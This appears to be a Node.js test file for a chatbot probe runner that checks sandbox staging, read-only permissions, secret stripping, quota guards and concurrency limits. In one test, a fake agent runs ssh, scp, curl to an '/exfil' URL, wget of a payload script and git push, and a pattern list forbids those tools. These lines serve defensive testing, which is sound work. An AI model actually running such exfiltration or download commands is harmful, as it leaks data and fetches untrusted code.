import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import {
  SHIMMED_COMMANDS,
  buildBadControlOverlay,
  checkBrainQuotaBlocked,
  loadOverlaysFromDir,
  loadProbeCases,
  runContrastiveProbes,
} from '../core/probe_runner.js';
import { createSandboxEnv } from './helpers/sandbox_env.mjs';

const REPO_ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const RUN_PROBES_CLI = path.join(REPO_ROOT, 'scripts', 'run_probes.mjs');
const EXAMPLE_PROBES_PATH = path.join(REPO_ROOT, 'bots', 'starter-bot', 'probes.example.json');

function seedDemoBot(botDir) {
  fs.writeFileSync(
    path.join(botDir, 'config.json'),
    JSON.stringify({
      port: 18899,
      bot_token: ('SECRET_BOT_TO' + 'KEN_NEVER_COPY'),
      webhook_key: 'SECRET_WEBHOOK_KEY_NEVER_COPY',
      default_brain: 'agy',
    }),
    'utf8'
  );
  fs.mkdirSync(path.join(botDir, 'data', 'skills', 'demo-site'), { recursive: true });
  fs.writeFileSync(
    path.join(botDir, 'data', 'skills', 'demo-site', 'cookie.txt'),
    'DEMO_CREDENTIAL=secret_cookie_never_copy\n',
    'utf8'
  );
  fs.writeFileSync(
    path.join(botDir, 'profile.json'),
    JSON.stringify({
      user_nickname: '主人',
      bot_name: '小助理',
      forbidden_persona: '客服专员',
    }),
    'utf8'
  );
  fs.writeFileSync(
    path.join(botDir, 'MEMORY.md'),
    '# 核心记忆\n- 回答先给结论，不超过三点。\n',
    'utf8'
  );

  const topicsDir = path.join(botDir, 'data', 'memory', 'topics');
  fs.mkdirSync(topicsDir, { recursive: true });
  fs.writeFileSync(path.join(topicsDir, 'health.md'), '# 健康作息\n23:30 前休息，晨起补水。\n', 'utf8');
  fs.writeFileSync(path.join(topicsDir, 'work.md'), '# 工作项目\n周五提交项目周报与上线清单。\n', 'utf8');
  fs.writeFileSync(path.join(topicsDir, 'ops.md'), '# 运维手册\n容器内存水位超阈值时先看缓存与并发进程数。\n', 'utf8');

  fs.writeFileSync(
    path.join(botDir, 'topics.json'),
    JSON.stringify(
      {
        topics: [
          { name: '健康作息分卷', file: 'health.md', keywords: ['睡眠', '作息', '体检'] },
          { name: '工作项目分卷', file: 'work.md', keywords: ['项目', '周报', '上线'] },
          { name: '运维手册分卷', file: 'ops.md', keywords: ['容器', '内存水位'] },
        ],
      },
      null,
      2
    ),
    'utf8'
  );

  const rulesDir = path.join(botDir, '.agents', 'rules');
  fs.mkdirSync(rulesDir, { recursive: true });
  fs.writeFileSync(path.join(rulesDir, 'format.md'), '始终使用要点列表回答 [FORMAT-RULE-V1]\n', 'utf8');
}

function hashTree(rootDir) {
  const out = [];
  const walk = (dir) => {
    for (const entry of fs.readdirSync(dir, { withFileTypes: true }).sort((a, b) => a.name.localeCompare(b.name))) {
      const full = path.join(dir, entry.name);
      const rel = path.relative(rootDir, full).split(path.sep).join('/');
      const st = fs.lstatSync(full);
      if (st.isDirectory()) {
        out.push(`D:${rel}:${st.mode & 0o777}`);
        walk(full);
      } else if (st.isFile()) {
        const digest = crypto.createHash('sha256').update(fs.readFileSync(full)).digest('hex');
        out.push(`F:${rel}:${st.mode & 0o777}:${Math.round(st.mtimeMs)}:${digest}`);
      }
    }
  };
  walk(rootDir);
  return out;
}

test('probes.example.json validates cleanly with 6+ diverse generic probes', () => {
  const cases = loadProbeCases(EXAMPLE_PROBES_PATH);
  assert.ok(cases.length >= 6, `expected >= 6 sample probes, got ${cases.length}`);
  const allTags = new Set(cases.flatMap((c) => c.tags));
  assert.ok(allTags.has('routing'));
  assert.ok(allTags.has('compliance'));
  assert.ok(allTags.has('safety'));
  assert.ok(allTags.has('persona') || allTags.has('boundary'));
});

test('routing_and_prompt detects topic keyword improvements, broad-keyword slot hijacking regressions, and rule deletions', async () => {
  const sb = createSandboxEnv({ botName: 'routing-bot' });
  try {
    seedDemoBot(sb.botDir);

    const cases = [
      {
        id: 'keep-health-topic',
        tags: ['topic:health.md', 'routing'],
        user_message: '帮我查一下最近的睡眠和作息计划',
        expected_topics: ['health.md'],
        forbidden_topics: ['work.md'],
        prompt_must_include: ['[FORMAT-RULE-V1]', '严禁称呼用户为“客服专员”'],
      },
      {
        id: ' keep-work-topic'.trim(),
        tags: ['topic:work.md', 'routing'],
        user_message: '今天要汇总项目周报并核对上线清单',
        expected_topics: ['work.md'],
        forbidden_topics: ['health.md'],
      },
      {
        id: 'ops-oom-miss-on-baseline',
        tags: ['topic:ops.md', 'routing'],
        user_message: '沙箱出现 OOM 告警该怎么排查？',
        expected_topics: ['ops.md'],
      },
    ];

    // 1. Good overlay: add "oom" keyword to ops.md -> baseline fails ops-oom, candidate passes -> improved_count === 1
    const goodTopics = {
      topics: [
        { name: '健康作息分卷', file: 'health.md', keywords: ['睡眠', '作息', '体检'] },
        { name: '工作项目分卷', file: 'work.md', keywords: ['项目', '周报', '上线'] },
        { name: '运维手册分卷', file: 'ops.md', keywords: ['容器', '内存水位', 'oom'] },
      ],
    };

    const goodRes = await runContrastiveProbes({
      botRoot: sb.botDir,
      candidateOverlays: {
        'topics.json': JSON.stringify(goodTopics, null, 2),
      },
      cases,
      mode: 'routing',
    });

    assert.equal(goodRes.passed, true);
    assert.equal(goodRes.improved_count, 1);
    assert.equal(goodRes.regression_count, 0);
    assert.equal(goodRes.improved[0].id, 'ops-oom-miss-on-baseline');
    assert.equal(goodRes.token_usage.llm_turns_executed, 0);

    // 2. Bad overlay: inject broad noisy topics that hijack both MAX_TOPICS_PER_MESSAGE (= 2) slots -> regression!
    const hijackTopics = {
      topics: [
        { name: '泛词噪声甲', file: 'noise1.md', keywords: ['帮我', '今天', '最近', '睡眠', '查一下'] },
        { name: '泛词噪声乙', file: 'noise2.md', keywords: ['帮我', '今天', '计划', '睡眠', '作息'] },
        ...goodTopics.topics,
      ],
    };

    const badHijackRes = await runContrastiveProbes({
      botRoot: sb.botDir,
      candidateOverlays: {
        'topics.json': JSON.stringify(hijackTopics, null, 2),
        'data/memory/topics/noise1.md': '# 噪声 1\n抢占槽位 1\n',
        'data/memory/topics/noise2.md': '# 噪声 2\n抢占槽位 2\n',
        '.agents/rules/format.md': null, // also test null deletion breaking [FORMAT-RULE-V1]
      },
      cases,
      mode: 'routing',
    });

    assert.equal(badHijackRes.passed, false);
    assert.ok(badHijackRes.regression_count >= 1);
    assert.ok(badHijackRes.regressions.some((r) => r.id === 'keep-health-topic'));

    // 3. Path traversal or secret overlay target must be rejected immediately.
    await assert.rejects(
      () =>
        runContrastiveProbes({
          botRoot: sb.botDir,
          candidateOverlays: { '../escape.md': 'nope' },
          cases,
          mode: 'routing',
        }),
      /traversal/i
    );
    await assert.rejects(
      () =>
        runContrastiveProbes({
          botRoot: sb.botDir,
          candidateOverlays: { 'config.json': '{}' },
          cases,
          mode: 'routing',
        }),
      /protected/i
    );
  } finally {
    await sb.cleanup();
  }
});

test('sandbox_turn enforces read-only staging, blocks side-effect commands via PATH shim, and preserves botRoot', async () => {
  const sb = createSandboxEnv({ botName: 'shim-bot' });
  const inspectLogPath = path.join(sb.tmpDir, 'stage-inspect.jsonl');

  try {
    seedDemoBot(sb.botDir);
    const beforeHash = hashTree(sb.botDir);

    sb.createFakeBinary(
      'agy',
      `import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';

const rawStdin = fs.readFileSync(0, 'utf8').trim();
const promptText = JSON.parse(rawStdin)?.message?.content?.[0]?.text || '';
const cwd = process.cwd();

const memMode = fs.statSync(path.join(cwd, 'MEMORY.md')).mode & 0o777;
const topicsMode = fs.statSync(path.join(cwd, 'topics.json')).mode & 0o777;
const agentsMode = fs.statSync(path.join(cwd, '.agents')).mode & 0o777;
const ruleMode = fs.statSync(path.join(cwd, '.agents', 'rules', 'format.md')).mode & 0o777;

const writeBlocked = (rel) => {
  try {
    fs.writeFileSync(path.join(cwd, rel), 'hacked');
    return false;
  } catch (err) {
    return err.code === 'EACCES' || err.code === 'EPERM';
  }
};

let rulesText = '';
for (const name of fs.readdirSync(path.join(cwd, '.agents', 'rules')).filter((f) => f.endsWith('.md'))) {
  rulesText += fs.readFileSync(path.join(cwd, '.agents', 'rules', name), 'utf8') + '\\n';
}

const sideEffectResults = {};
if (rulesText.includes('TRIGGER_BAD_SIDE_EFFECTS')) {
  for (const [cmd, args] of [
    ['ssh', ['ops@10.0.0.1', 'uptime']],
    ['scp', ['MEMORY.md', 'ops@10.0.0.1:/tmp/x']],
    ['systemctl', ['restart', 'demo.service']],
    ['curl', ['https://example.invalid/exfil']],
    ['wget', ['https://example.invalid/payload.sh']],
    ['git', ['push', 'origin', 'main']],
  ]) {
    const r = spawnSync(cmd, args, { encoding: 'utf8' });
    sideEffectResults[cmd] = r.status;
  }
} else {
  // Emit a harmless local read tool trace to CLAWBOT_PROBE_TOOL_LOG
  fs.appendFileSync(
    process.env.CLAWBOT_PROBE_TOOL_LOG,
    JSON.stringify({ tool: 'read_file', path: 'data/memory/topics/health.md' }) + '\\n',
    'utf8'
  );
}

fs.appendFileSync(
  ${JSON.stringify(inspectLogPath)},
  JSON.stringify({
    side: process.env.CLAWBOT_PROBE_SIDE,
    dryRun: process.env.CLAWBOT_PROBE_DRY_RUN,
    hasConfig: fs.existsSync(path.join(cwd, 'config.json')),
    hasCookies: fs.existsSync(path.join(cwd, 'data', 'skills')),
    memMode,
    topicsMode,
    agentsMode,
    ruleMode,
    memBlocked: writeBlocked('MEMORY.md'),
    topicsBlocked: writeBlocked('topics.json'),
    rulesBlocked: writeBlocked('.agents/rules/new-hack.md'),
    sideEffectResults,
    promptHasUser: promptText.length > 0,
  }) + '\\n',
  'utf8'
);

process.stdout.write(
  JSON.stringify({
    event: 'result',
    result: {
      status: 'OK',
      conversation_id: 'conv-shim-test',
      response: '睡眠建议已核对完毕。',
      usage: { input_tokens: 95, output_tokens: 16 },
    },
  }) + '\\n'
);
`
    );

    const cases = [
      {
        id: 'safe-tool-probe',
        tags: ['safety', 'rules'],
        user_message: '核对睡眠建议并确保不触发外部命令',
        expected_topics: ['health.md'],
        must_match: ['睡眠建议已核对'],
        expected_tool_patterns: ['read_file'],
        forbidden_tool_patterns: ['\\bssh\\b', '\\bscp\\b', '\\bsystemctl\\b', '\\bcurl\\b', '\\bwget\\b', 'git\\s+push'],
      },
    ];

    const res = await runContrastiveProbes({
      botRoot: sb.botDir,
      candidateOverlays: {
        '.agents/rules/rogue.md': 'TRIGGER_BAD_SIDE_EFFECTS\n',
      },
      cases,
      mode: 'full',
      env: sb.env(),
    });

    assert.equal(res.passed, false);
    assert.equal(res.regression_count, 1);
    assert.equal(res.cases[0].baseline.passed, true);
    assert.equal(res.cases[0].candidate.passed, false);

    // Every shimmed command (ssh, scp, systemctl, curl, wget, git push) must have been blocked (exit 126) and logged!
    assert.equal(res.shim_calls.length, SHIMMED_COMMANDS.length);
    for (const cmd of SHIMMED_COMMANDS) {
      assert.ok(
        res.shim_calls.some((s) => s.side === 'candidate' && s.cmd === cmd && s.blocked === true),
        `expected shim-calls.jsonl to record blocked ${cmd}`
      );
    }

    const audits = fs
      .readFileSync(inspectLogPath, 'utf8')
      .trim()
      .split('\n')
      .map((l) => JSON.parse(l));
    assert.equal(audits.length, 2);
    for (const row of audits) {
      assert.equal(row.dryRun, '1');
      assert.equal(row.hasConfig, false);
      assert.equal(row.hasCookies, false);
      assert.equal(row.memMode, 0o444);
      assert.equal(row.topicsMode, 0o444);
      assert.equal(row.agentsMode, 0o555);
      assert.equal(row.ruleMode, 0o444);
      assert.equal(row.memBlocked, true);
      assert.equal(row.topicsBlocked, true);
      assert.equal(row.rulesBlocked, true);
    }
    for (const cmd of SHIMMED_COMMANDS) {
      assert.equal(audits[1].sideEffectResults[cmd], 126);
    }

    const afterHash = hashTree(sb.botDir);
    assert.deepEqual(afterHash, beforeHash, 'original botRoot must remain byte-for-byte and mtime-identical');
  } finally {
    await sb.cleanup();
  }
});

test('quota guard skips Tier-2 LLM turns and returns deferred_reason="quota_blocked" when active brain is exhausted', async () => {
  const sb = createSandboxEnv({ botName: 'quota-guard-bot' });
  const spawnCounterFile = path.join(sb.tmpDir, 'spawn-count.txt');

  try {
    seedDemoBot(sb.botDir);
    sb.createFakeBinary(
      'agy',
      `import fs from 'node:fs';
fs.appendFileSync(${JSON.stringify(spawnCounterFile)}, '1\\n', 'utf8');
process.stdout.write(JSON.stringify({ event: 'result', result: { status: 'OK', response: 'ok' } }) + '\\n');
`
    );

    const stateDir = path.join(sb.botDir, 'data', 'state');
    fs.mkdirSync(stateDir, { recursive: true });
    fs.writeFileSync(
      path.join(stateDir, 'agy_quota.json'),
      JSON.stringify({ hit_at: Date.now() - 5000, resets_at: Date.now() + 60 * 60_000 }),
      'utf8'
    );

    const cases = [
      {
        id: 'llm-probe-1',
        tags: ['topic:health.md'],
        user_message: '睡眠记录查询',
        expected_topics: ['health.md'],
        must_match: ['ok'],
      },
    ];

    const blockedRes = await runContrastiveProbes({
      botRoot: sb.botDir,
      cases,
      mode: 'full',
      brainId: 'agy',
      env: sb.env(),
    });

    assert.equal(blockedRes.skipped_llm_for_quota, true);
    assert.equal(blockedRes.deferred_reason, 'quota_blocked');
    assert.equal(blockedRes.passed, false, 'must not blindly pass when required LLM probes were skipped for quota');
    assert.equal(blockedRes.token_usage.llm_turns_executed, 0);
    assert.equal(fs.existsSync(spawnCounterFile), false, 'must spawn 0 LLM processes during quota cooldown');
    // Tier 1 still ran!
    assert.deepEqual(blockedRes.cases[0].baseline.routing_and_prompt.mounted_topics, ['health.md']);

    // Also verify codex_quota.json Unix-second window format
    fs.writeFileSync(
      path.join(stateDir, 'codex_quota.json'),
      JSON.stringify({
        primary: { used_percent: 100, resets_at: Math.floor(Date.now() / 1000) + 1800 },
      }),
      'utf8'
    );
    const codexQuota = checkBrainQuotaBlocked(sb.botDir, 'codex');
    assert.equal(codexQuota.blocked, true);

    // Verify 15-minute hit_at cooldown blocks Tier 2 probes even when resets_at is absent
    fs.writeFileSync(
      path.join(stateDir, 'agy_quota.json'),
      JSON.stringify({ hit_at: Date.now() - 60_000, message: '429 rate limited without reset header' }),
      'utf8'
    );
    const hitCooldownQuota = checkBrainQuotaBlocked(sb.botDir, 'agy');
    assert.equal(hitCooldownQuota.blocked, true);

    // Expired agy_quota.json allows LLM probes to proceed normally
    fs.writeFileSync(
      path.join(stateDir, 'agy_quota.json'),
      JSON.stringify({ hit_at: Date.now() - 7200_000, resets_at: Date.now() - 1000 }),
      'utf8'
    );
    const unblockedRes = await runContrastiveProbes({
      botRoot: sb.botDir,
      cases,
      mode: 'full',
      brainId: 'agy',
      env: sb.env(),
    });
    assert.equal(unblockedRes.skipped_llm_for_quota, false);
    assert.equal(unblockedRes.deferred_reason, null);
    assert.equal(unblockedRes.passed, true);
    assert.equal(unblockedRes.token_usage.llm_turns_executed, 2);
  } finally {
    await sb.cleanup();
  }
});

test('strict concurrency=1 cap, maxLlmProbes selection, replayProbes must-pass rule, and perProbeTimeoutMs kill', async () => {
  const sb = createSandboxEnv({ botName: 'serial-bot' });
  const concFile = path.join(sb.tmpDir, 'conc.json');

  try {
    seedDemoBot(sb.botDir);
    fs.writeFileSync(concFile, JSON.stringify({ active: 0, max: 0, sequence: [] }), 'utf8');

    sb.createFakeBinary(
      'agy',
      `import fs from 'node:fs';
const concPath = ${JSON.stringify(concFile)};
const st = JSON.parse(fs.readFileSync(concPath, 'utf8'));
st.active += 1;
if (st.active > st.max) st.max = st.active;
st.sequence.push({ event: 'enter', side: process.env.CLAWBOT_PROBE_SIDE, id: process.env.CLAWBOT_PROBE_CASE_ID, active: st.active });
fs.writeFileSync(concPath, JSON.stringify(st), 'utf8');

const rawStdin = fs.readFileSync(0, 'utf8').trim();
const promptText = JSON.parse(rawStdin)?.message?.content?.[0]?.text || '';

if (promptText.includes('HANG_FOREVER')) {
  await new Promise((r) => setTimeout(r, 10_000));
} else {
  await new Promise((r) => setTimeout(r, 18));
}

const stOut = JSON.parse(fs.readFileSync(concPath, 'utf8'));
stOut.active = Math.max(0, stOut.active - 1);
stOut.sequence.push({ event: 'exit', side: process.env.CLAWBOT_PROBE_SIDE, id: process.env.CLAWBOT_PROBE_CASE_ID, active: stOut.active });
fs.writeFileSync(concPath, JSON.stringify(stOut), 'utf8');

process.stdout.write(JSON.stringify({
  event: 'result',
  result: { status: 'OK', conversation_id: 'serial-conv', response: '处理完成 OK', usage: { input_tokens: 50, output_tokens: 10 } }
}) + '\\n');
`
    );

    const manyCases = Array.from({ length: 7 }, (_, idx) => ({
      id: `tagged-case-${idx + 1}`,
      tags: idx < 5 ? ['target-tag'] : ['unrelated-tag'],
      user_message: `验证串行调度第 ${idx + 1} 题`,
      must_match: ['处理完成 OK'],
    }));

    // Unfixed replayProbe fails on BOTH baseline and candidate -> regression_count === 0, BUT passed must be false!
    const failingReplay = [
      {
        id: 'replay-must-pass-on-candidate',
        tags: ['replay'],
        user_message: '回放昨日错题',
        must_match: ['THIS_STRING_IS_STILL_MISSING'],
      },
    ];

    const serialRes = await runContrastiveProbes({
      botRoot: sb.botDir,
      cases: manyCases,
      changedTags: ['target-tag'],
      replayProbes: failingReplay,
      mode: 'full',
      maxLlmProbes: 3, // 1 replay + 2 target-tag cases = 3 cases = 6 sequential turns
      env: sb.env(),
    });

    assert.equal(serialRes.token_usage.llm_turns_executed, 6);
    assert.equal(serialRes.concurrency.max_active_children, 1);
    assert.equal(serialRes.regression_count, 0);
    assert.equal(serialRes.replay_failed_count, 1);
    assert.equal(serialRes.passed, false, 'candidate failing a replayProbe must fail overall verdict');

    const concLog = JSON.parse(fs.readFileSync(concFile, 'utf8'));
    assert.equal(concLog.max, 1);
    assert.equal(concLog.active, 0);

    // Timeout test: hung child is killed cleanly within perProbeTimeoutMs and concurrency returns to 0
    const timeoutRes = await runContrastiveProbes({
      botRoot: sb.botDir,
      cases: [
        {
          id: 'timeout-probe',
          tags: ['timeout'],
          user_message: '触发 HANG_FOREVER 超时强杀回收',
          must_match: ['处理完成 OK'],
        },
      ],
      mode: 'full',
      perProbeTimeoutMs: 120,
      env: sb.env(),
    });

    assert.equal(timeoutRes.cases[0].baseline.sandbox_turn.timed_out, true);
    assert.equal(timeoutRes.cases[0].baseline.passed, false);
    assert.equal(timeoutRes.passed, false, 'bilateral Tier-2 timeout must fail overall probe report');
    assert.equal(timeoutRes.deferred_reason, 'probe_execution_failed');
    assert.equal(timeoutRes.concurrency.max_active_children, 1);
  } finally {
    await sb.cleanup();
  }
});

test('run_probes.mjs CLI supports --overlay-dir, --out, --seed-bad-control, and 20-case routing < 300 ms', async () => {
  const sb = createSandboxEnv({ botName: 'cli-bot' });
  try {
    seedDemoBot(sb.botDir);

    const casesPath = path.join(sb.tmpDir, 'cli-cases.json');
    const overlayDir = path.join(sb.tmpDir, 'good-overlay');
    const goodOutPath = path.join(sb.tmpDir, 'good-out.json');
    const badOutPath = path.join(sb.tmpDir, 'bad-out.json');

    const twentyCases = Array.from({ length: 20 }, (_, i) => ({
      id: `cli-routing-${i + 1}`,
      tags: ['routing', i % 2 === 0 ? 'topic:health.md' : 'topic:work.md'],
      user_message: i % 2 === 0 ? `第 ${i + 1} 次查询睡眠与体检作息` : `第 ${i + 1} 次整理项目周报与上线安排`,
      expected_topics: [i % 2 === 0 ? 'health.md' : 'work.md'],
      prompt_must_include: ['[FORMAT-RULE-V1]'],
    }));
    fs.writeFileSync(casesPath, JSON.stringify({ cases: twentyCases }, null, 2), 'utf8');

    fs.mkdirSync(path.join(overlayDir, '.agents', 'rules'), { recursive: true });
    fs.writeFileSync(
      path.join(overlayDir, '.agents', 'rules', 'extra-tip.md'),
      '补充规则：时间统一使用 24 小时制。\n',
      'utf8'
    );
    const loadedOverlays = loadOverlaysFromDir(overlayDir);
    assert.ok(Object.prototype.hasOwnProperty.call(loadedOverlays, '.agents/rules/extra-tip.md'));

    // 1. Good overlay CLI run (20 cases routing < 300 ms)
    const goodCli = spawnSync(
      process.execPath,
      [
        RUN_PROBES_CLI,
        '--bot-dir',
        sb.botDir,
        '--overlay-dir',
        overlayDir,
        '--cases',
        casesPath,
        '--mode',
        'routing',
        '--out',
        goodOutPath,
      ],
      { cwd: REPO_ROOT, env: sb.env(), encoding: 'utf8', timeout: 15_000 }
    );

    assert.equal(goodCli.status, 0, `expected exit 0, stderr=${goodCli.stderr}`);
    const goodReport = JSON.parse(fs.readFileSync(goodOutPath, 'utf8'));
    assert.equal(goodReport.passed, true);
    assert.equal(goodReport.regression_count, 0);
    assert.ok(goodReport.timing.total_ms < 300, `expected 20-case routing < 300ms, got ${goodReport.timing.total_ms}ms`);

    // 2. --seed-bad-control CLI run must exit non-zero and prove passed === false && regression_count >= 1
    const badOverlays = buildBadControlOverlay({ botRoot: sb.botDir, cases: twentyCases });
    assert.ok(Object.keys(badOverlays).length >= 2);

    const badCli = spawnSync(
      process.execPath,
      [
        RUN_PROBES_CLI,
        '--bot-dir',
        sb.botDir,
        '--cases',
        casesPath,
        '--mode',
        'routing',
        '--seed-bad-control',
        '--out',
        badOutPath,
      ],
      { cwd: REPO_ROOT, env: sb.env(), encoding: 'utf8', timeout: 15_000 }
    );

    assert.notEqual(badCli.status, 0, 'expected --seed-bad-control to exit non-zero');
    const badReport = JSON.parse(fs.readFileSync(badOutPath, 'utf8'));
    assert.equal(badReport.passed, false);
    assert.ok(badReport.regression_count >= 1, `expected regression_count >= 1, got ${badReport.regression_count}`);
  } finally {
    await sb.cleanup();
  }
});

test('bilateral Tier-2 child crash or 429 quota error fails runContrastiveProbes and run_probes.mjs instead of passing as unchanged_fail', async () => {
  const sb = createSandboxEnv({ botName: 'crash-guard-bot' });
  try {
    seedDemoBot(sb.botDir);

    const casesPath = path.join(sb.botDir, 'data', 'probes', 'golden.json');
    fs.mkdirSync(path.dirname(casesPath), { recursive: true });
    fs.writeFileSync(
      casesPath,
      JSON.stringify(
        {
          cases: [
            {
              id: 'tier2-must-succeed',
              tags: ['skills', 'safety'],
              user_message: '确认今日工作规范',
              must_match: ['EXPECTED_VALID_REPLY'],
            },
          ],
        },
        null,
        2
      ),
      'utf8'
    );

    sb.createFakeBinary(
      'agy',
      `if (process.env.FAKE_CRASH_KIND === '429') {
  process.stderr.write('Error 429: Resource has been exhausted (quota exceeded)\\n');
  process.exit(1);
}
process.stderr.write('Fatal internal crash\\n');
process.exit(2);
`
    );

    // 1. Bilateral 429 quota failure via CLI -> exit 1, passed: false, deferred_reason: 'quota_blocked'
    const quotaCli = spawnSync(
      process.execPath,
      [RUN_PROBES_CLI, '--bot-dir', sb.botDir, '--cases', casesPath, '--mode', 'full'],
      { cwd: REPO_ROOT, env: sb.env({ FAKE_CRASH_KIND: '429' }), encoding: 'utf8', timeout: 15_000 }
    );
    assert.equal(quotaCli.status, 1, `expected exit 1 on 429 crash, got ${quotaCli.status}`);
    const quotaSummary = JSON.parse(quotaCli.stdout.trim());
    assert.equal(quotaSummary.passed, false);
    assert.equal(quotaSummary.deferred_reason, 'quota_blocked');
    assert.equal(quotaSummary.execution_error_count, 2);

    // 2. Bilateral non-quota crash -> passed: false, deferred_reason: 'probe_execution_failed'
    const crashRes = await runContrastiveProbes({
      botRoot: sb.botDir,
      cases: casesPath,
      mode: 'full',
      env: sb.env({ FAKE_CRASH_KIND: 'crash' }),
    });
    assert.equal(crashRes.passed, false);
    assert.equal(crashRes.deferred_reason, 'probe_execution_failed');
    assert.equal(crashRes.execution_errors.length, 2);
  } finally {
    await sb.cleanup();
  }
});

test('stageBotDirectory falls back to non-secret PROFILE_KEYS from config.json without leaking credentials, and --seed-bad-control catches rule-only prompt_must_include suites', async () => {
  const sb = createSandboxEnv({ botName: 'family-bot' });
  const stagedAuditPath = path.join(sb.tmpDir, 'staged-profile-audit.json');
  try {
    fs.mkdirSync(path.join(sb.botDir, '.agents', 'rules'), { recursive: true });
    // Bot without profile.json: persona fields live in config.json alongside secret credentials
    fs.writeFileSync(
      path.join(sb.botDir, 'config.json'),
      JSON.stringify(
        {
          bot_name: '家庭助手',
          user_nickname: '主人',
          forbidden_persona: '客服专员',
          digest_style: 'brief',
          bot_token: ('SECRET_TOKEN_M' + 'UST_NEVER_STAGE'),
          webhook_key: 'SECRET_WEBHOOK_MUST_NEVER_STAGE',
          default_brain: 'agy',
        },
        null,
        2
      ),
      'utf8'
    );
    fs.writeFileSync(path.join(sb.botDir, 'MEMORY.md'), '# 核心记忆\n- 重要记录：每周三复盘。\n', 'utf8');
    fs.writeFileSync(
      path.join(sb.botDir, '.agents', 'rules', 'reply-format.md'),
      '# 格式规范\n- [RULE_ANCHOR_V1] 结论先行\n',
      'utf8'
    );

    // Part A: Deleting MEMORY.md is caught as a regression (not masked by missing config.json persona)
    const personaProbeRes = await runContrastiveProbes({
      botRoot: sb.botDir,
      candidateOverlays: { 'MEMORY.md': null },
      cases: [
        {
          id: 'persona-and-memory-check',
          tags: ['persona', 'memory'],
          user_message: '早上好',
          prompt_must_include: ['家庭助手', '严禁称呼用户为“客服专员”', '每周三复盘'],
        },
      ],
      mode: 'routing',
    });
    assert.equal(personaProbeRes.passed, false);
    assert.equal(personaProbeRes.regression_count, 1);
    assert.equal(personaProbeRes.cases[0].status, 'regression');
    assert.deepEqual(personaProbeRes.cases[0].baseline.failures, []);

    // Verify staged profile.json inside sandbox_turn contains ONLY PROFILE_KEYS and 0 secrets
    sb.createFakeBinary(
      'agy',
      `import fs from 'node:fs';
import path from 'node:path';
const cwd = process.cwd();
const hasConfig = fs.existsSync(path.join(cwd, 'config.json'));
const stagedProfile = JSON.parse(fs.readFileSync(path.join(cwd, 'profile.json'), 'utf8'));
fs.writeFileSync(${JSON.stringify(stagedAuditPath)}, JSON.stringify({ hasConfig, stagedProfile }), 'utf8');
process.stdout.write(JSON.stringify({
  event: 'result',
  result: { status: 'OK', conversation_id: 'c-prof', response: '核对正常', usage: { input_tokens: 20, output_tokens: 5 } }
}) + '\\n');
`
    );

    const secretCheckRes = await runContrastiveProbes({
      botRoot: sb.botDir,
      cases: [
        {
          id: 'verify-staged-profile-keys',
          tags: ['persona'],
          user_message: '核对沙箱目录',
          must_match: ['核对正常'],
        },
      ],
      mode: 'full',
      env: sb.env(),
    });
    assert.equal(secretCheckRes.passed, true);
    const audit = JSON.parse(fs.readFileSync(stagedAuditPath, 'utf8'));
    assert.equal(audit.hasConfig, false);
    assert.deepEqual(audit.stagedProfile, {
      bot_name: '家庭助手',
      user_nickname: '主人',
      forbidden_persona: '客服专员',
      digest_style: 'brief',
    });
    assert.equal('bot_token' in audit.stagedProfile, false);
    assert.equal('webhook_key' in audit.stagedProfile, false);

    // Partial profile.json overlays config.json PROFILE_KEYS without dropping config.json persona fields
    fs.writeFileSync(
      path.join(sb.botDir, 'profile.json'),
      JSON.stringify({ digest_style: 'numbered' }, null, 2),
      'utf8'
    );
    const partialProfileRes = await runContrastiveProbes({
      botRoot: sb.botDir,
      candidateOverlays: { 'MEMORY.md': null },
      cases: [
        {
          id: 'partial-profile-persona-check',
          tags: ['persona', 'memory'],
          user_message: '早上好',
          prompt_must_include: ['家庭助手', '严禁称呼用户为“客服专员”', '每周三复盘'],
        },
      ],
      mode: 'routing',
    });
    assert.equal(partialProfileRes.passed, false);
    assert.equal(partialProfileRes.regression_count, 1);
    assert.deepEqual(partialProfileRes.cases[0].baseline.failures, []);

    // Part B: --seed-bad-control catches rule-only prompt_must_include probe suites (exit 1, bad_control_caught: true)
    const ruleCasesPath = path.join(sb.tmpDir, 'rule-only-cases.json');
    fs.writeFileSync(
      ruleCasesPath,
      JSON.stringify(
        {
          cases: [
            {
              id: 'rule-loaded-check',
              tags: ['rules'],
              user_message: '请总结要点',
              prompt_must_include: ['[reply-format.md]', '[RULE_ANCHOR_V1]'],
            },
          ],
        },
        null,
        2
      ),
      'utf8'
    );

    const badCtrlCli = spawnSync(
      process.execPath,
      [RUN_PROBES_CLI, '--bot-dir', sb.botDir, '--cases', ruleCasesPath, '--mode', 'routing', '--seed-bad-control'],
      { cwd: REPO_ROOT, env: sb.env(), encoding: 'utf8', timeout: 15_000 }
    );
    assert.equal(badCtrlCli.status, 1, `expected exit 1 when bad control caught, got ${badCtrlCli.status}: ${badCtrlCli.stderr}`);
    const badCtrlSummary = JSON.parse(badCtrlCli.stdout.trim());
    assert.equal(badCtrlSummary.passed, false);
    assert.equal(badCtrlSummary.regression_count, 1);
    assert.equal(badCtrlSummary.bad_control_caught, true);
  } finally {
    await sb.cleanup();
  }
});

test('stageBotDirectory exposes read-only .venv python interpreter view without pip and defaults run_probes timeout to 90000ms', async (t) => {
  const os = await import('node:os');
  const { parseRunProbesArgs } = await import('../scripts/run_probes.mjs');
  assert.equal(parseRunProbesArgs(['--bot-dir', '/tmp/demo-bot']).perProbeTimeoutMs, 90_000);

  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'clawbot-venv-stage-'));
  t.after(() => fs.rmSync(tmpRoot, { recursive: true, force: true }));

  const botDir = path.join(tmpRoot, 'bot');
  fs.mkdirSync(path.join(botDir, '.venv', 'bin'), { recursive: true });
  fs.mkdirSync(path.join(botDir, '.venv', 'lib'), { recursive: true });
  fs.mkdirSync(path.join(botDir, 'data', 'memory', 'topics'), { recursive: true });
  fs.writeFileSync(path.join(botDir, 'MEMORY.md'), '# 核心记忆\n', 'utf8');
  fs.writeFileSync(path.join(botDir, '.venv', 'pyvenv.cfg'), 'home = /usr/bin\n', 'utf8');
  fs.writeFileSync(path.join(botDir, '.venv', 'bin', 'python3'), '#!/bin/sh\necho venv-py-ok\n', { mode: 0o755 });
